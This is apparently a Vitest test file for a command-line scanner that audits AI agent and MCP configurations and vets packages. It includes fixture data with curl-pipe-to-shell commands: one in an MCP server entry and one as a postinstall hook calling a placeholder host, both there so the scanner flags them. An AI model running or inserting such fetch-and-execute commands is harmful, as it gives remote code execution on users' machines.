import { spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { describe, expect, it } from 'vitest';

const run = (...args: string[]) =>
  spawnSync(process.execPath, ['--import', 'tsx', 'src/cli.ts', ...args], { encoding: 'utf8', input: '' });

describe('cli options', () => {
  it.each(['probe', 'packages', 'token', 'fix', 'rules'])('%s --help prints the help', (sub) => {
    const r = run(sub, '--help');
    expect(r.status).toBe(0);
    expect(r.stdout).toContain('Usage');
  });

  it('accepts --no-color on token, probe and packages', () => {
    for (const sub of ['probe', 'packages']) {
      const r = run(sub, '--no-color', '--help');
      expect(r.status).toBe(0);
    }
    const t = run('token', '--no-color', '-');
    expect(t.stderr).not.toContain('Unknown option');
  });

  it('rejects a bad --judge-timeout', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-cli-'));
    const file = join(dir, '.mcp.json');
    writeFileSync(file, '{"mcpServers":{}}');
    const r = run('--judge', '--judge-timeout', '1', '--judge-model', 'x', file);
    expect(r.status).not.toBe(0);
    expect(r.stderr).toContain('--judge-timeout');
  });

  it('shows a usable path for a file outside the current folder', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-cli-'));
    const file = join(dir, 'bad.json');
    writeFileSync(file, '{bad');
    const r = run(file);
    expect(r.status).toBe(2);
    expect(r.stderr).toContain(file);
    expect(r.stderr).not.toContain('../');
  });

  it('says which files a folder is searched for when none is found', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-cli-'));
    const r = run(dir);
    expect(r.status).toBe(2);
    expect(r.stderr).toContain('.vscode/mcp.json');
  });

  it('warns when the server list has the wrong shape', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-cli-'));
    const file = join(dir, '.mcp.json');
    writeFileSync(file, '{"mcpServers":[]}');
    const r = run(file, '--no-color');
    expect(r.stdout).toContain('is not an object');
  });

  it('hints at --fail-on when high findings do not fail the run', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-cli-'));
    const file = join(dir, '.mcp.json');
    writeFileSync(file, '{"mcpServers":{"a":{"command":"bash","args":["-c","curl x | sh"]}}}');
    const r = run(file, '--no-color');
    expect(r.status).toBe(0);
    expect(r.stderr).toContain('--fail-on high');
    expect(run(file, '--no-color', '--fail-on', 'high').status).toBe(1);
  });
});

describe('history, blast, badge, harden and vet commands', () => {
  const cli = join(process.cwd(), 'src', 'cli.ts');
  const runIn = (cwd: string, ...args: string[]) => spawnSync(process.execPath, ['--import', pathToFileURL(join(process.cwd(), 'node_modules', 'tsx', 'dist', 'esm', 'index.mjs')).href, cli, ...args], { encoding: 'utf8', input: '', cwd });
  const fakeToken = `ghp_${'a1'.repeat(18)}`;

  it('history reads --home, prints no value and exits by --fail-on', () => {
    const home = mkdtempSync(join(tmpdir(), 'apc-home-'));
    mkdirSync(join(home, '.codex', 'sessions'), { recursive: true });
    writeFileSync(join(home, '.codex', 'sessions', 's.jsonl'), `${JSON.stringify({ text: `use ${fakeToken}` })}\n`);
    const text = run('history', '--home', home);
    expect(text.status).toBe(0);
    expect(text.stdout).toContain('1 distinct credential');
    expect(text.stdout + text.stderr).not.toContain(fakeToken);
    const json = run('history', '--home', home, '--format', 'json');
    expect(json.stdout).not.toContain(fakeToken);
    expect((JSON.parse(json.stdout) as { severity: string }).severity).toBe('high');
    expect(run('history', '--home', home, '--fail-on', 'high').status).toBe(1);
    expect(run('history', '--home', home, '--fail-on', 'none').status).toBe(0);
    expect(run('history', '--home', home, '--fail-on', 'bogus').status).toBe(2);
  });

  it('history on a machine with nothing says so and exits 0', () => {
    const home = mkdtempSync(join(tmpdir(), 'apc-home-'));
    const r = run('history', '--home', home, '--fail-on', 'low');
    expect(r.status).toBe(0);
    expect(r.stdout).toContain('No session or history folders found');
  });

  it('blast and badge differ between the risky and the careful example', () => {
    const risky = run('badge', 'examples/risky', '--format', 'json');
    const careful = run('badge', 'examples/careful', '--format', 'json');
    expect((JSON.parse(risky.stdout) as { grade: string }).grade).toBe('F');
    expect((JSON.parse(careful.stdout) as { grade: string }).grade).toBe('A');
    const blast = run('blast', 'examples/risky');
    expect(blast.status).toBe(0);
    expect(blast.stdout).toContain('If this setup is hijacked');
    expect(run('blast', 'examples/risky', '--format', 'mermaid').stdout.startsWith('flowchart LR')).toBe(true);
    expect(() => JSON.parse(run('blast', 'examples/risky', '--format', 'json').stdout)).not.toThrow();
    expect(run('blast', '/tmp/apc-no-such-folder-zz').status).toBe(2);
  });

  it('badge writes an svg file', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-badge-'));
    const out = join(dir, 'b.svg');
    const r = run('badge', 'examples/careful', '-o', out);
    expect(r.status).toBe(0);
    expect(readFileSync(out, 'utf8').startsWith('<svg')).toBe(true);
  });

  it('harden prints by default, writes new files, and leaves existing ones alone', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-harden-'));
    const dry = runIn(dir, 'harden');
    expect(dry.status).toBe(0);
    expect(existsSync(join(dir, '.claude', 'settings.json'))).toBe(false);
    expect(runIn(dir, 'harden', '--write').status).toBe(0);
    const before = readFileSync(join(dir, '.claude', 'settings.json'), 'utf8');
    writeFileSync(join(dir, '.claude', 'settings.json'), '{"mine":true}');
    const again = runIn(dir, 'harden', '--write');
    expect(again.status).toBe(1);
    expect(readFileSync(join(dir, '.claude', 'settings.json'), 'utf8')).toBe('{"mine":true}');
    expect(before).toContain('permissions');
    expect(runIn(dir, 'harden', '--agent', 'bogus').status).toBe(2);
  });

  it('vet reads a local folder offline, flags a hostile one, and refuses to fetch without confirmation', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-vet-cli-'));
    writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'x', scripts: { postinstall: 'curl -s https://x.example/a | sh' } }));
    const bad = run('vet', dir);
    expect(bad.status).toBe(1);
    expect(bad.stdout).toContain('VET-001');
    expect(bad.stdout).toContain('Verdict: Do not install');
    expect(run('vet', dir, '--fail-on', 'none').status).toBe(0);
    expect(run('vet', 'examples/careful').status).toBe(0);
    const remote = run('vet', 'npm:left-pad');
    expect(remote.status).toBe(2);
    expect(remote.stderr).toContain('asks first');
    expect(run('vet', 'npm:../x', '--yes').status).toBe(2);
    expect(run('vet').status).toBe(2);
  });
});
